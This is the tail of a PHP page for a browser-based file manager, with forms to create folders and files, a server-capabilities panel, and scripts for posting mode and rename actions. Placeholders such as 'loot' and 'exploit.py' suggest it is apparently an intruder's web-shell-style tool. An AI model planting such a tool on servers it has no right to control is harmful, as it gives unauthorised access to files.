        <input type="text" name="name" placeholder="loot" required>
        <button type="submit">Create</button>
        <input type="hidden" name="csrf" value="<?php echo h($_SESSION['csrf']); ?>">
        <input type="hidden" name="action" value="mkdir">
      </form>
      <form class="panel box" method="post">
        <strong style="font-size:12px">New File</strong>
        <input type="text" name="name" placeholder="exploit.py" required>
        <button type="submit">Create</button>
        <input type="hidden" name="csrf" value="<?php echo h($_SESSION['csrf']); ?>">
        <input type="hidden" name="action" value="newfile">
      </form>
      <div class="panel box">
        <strong style="font-size:12px">Capabilities</strong>
        <div class="kv"><span>PHP</span><span><?php echo h(PHP_VERSION); ?></span></div>
        <div class="kv"><span>ZipArchive</span><span><?php echo class_exists('ZipArchive') ? 'yes' : 'no'; ?></span></div>
        <div class="kv"><span>PharData</span><span><?php echo class_exists('PharData') ? 'yes' : 'no'; ?></span></div>
        <div class="kv"><span>posix</span><span><?php echo function_exists('posix_getpwuid') ? 'yes' : 'no'; ?></span></div>
        <div class="kv"><span>Free</span><span><?php echo h(safe_free_space($currentDir)); ?></span></div>
      </div>
    </aside>
  </main>

  <form id="actForm" method="post" style="display:none">
    <input type="hidden" name="csrf" value="<?php echo h($_SESSION['csrf']); ?>">
    <input type="hidden" name="action" id="actAction">
    <input type="hidden" name="target" id="actTarget">
    <input type="hidden" name="mode" id="actMode">
    <input type="hidden" name="new_name" id="actName">
  </form>

  <script>
    function postAction(action, target, field, val) {
      if (field && (val === null || val === '')) return;
      document.getElementById('actAction').value = action;
      document.getElementById('actTarget').value = target;
      document.getElementById('actMode').value = field === 'mode' ? val : '';
      document.getElementById('actName').value = field === 'new_name' ? val : '';
      document.getElementById('actForm').submit();
    }
    var chkAll = document.getElementById('chkAll');
    if (chkAll) {
      chkAll.addEventListener('change', function() {
        var boxes = document.querySelectorAll('.rowChk');
        for (var i = 0; i < boxes.length; i++) boxes[i].checked = chkAll.checked;
      });
    }
    var filter = document.getElementById('filter');
    var rows = document.querySelectorAll('#tbl tbody tr[data-name]');
    if (filter) {
      filter.addEventListener('input', function() {
        var q = filter.value.replace(/^\s+|\s+$/g, '').toLowerCase();
        for (var i = 0; i < rows.length; i++) {
          var name = rows[i].getAttribute('data-name') || '';
          rows[i].style.display = (!q || name.indexOf(q) !== -1) ? '' : 'none';
        }
      });
    }
  </script>
</body>
</html>
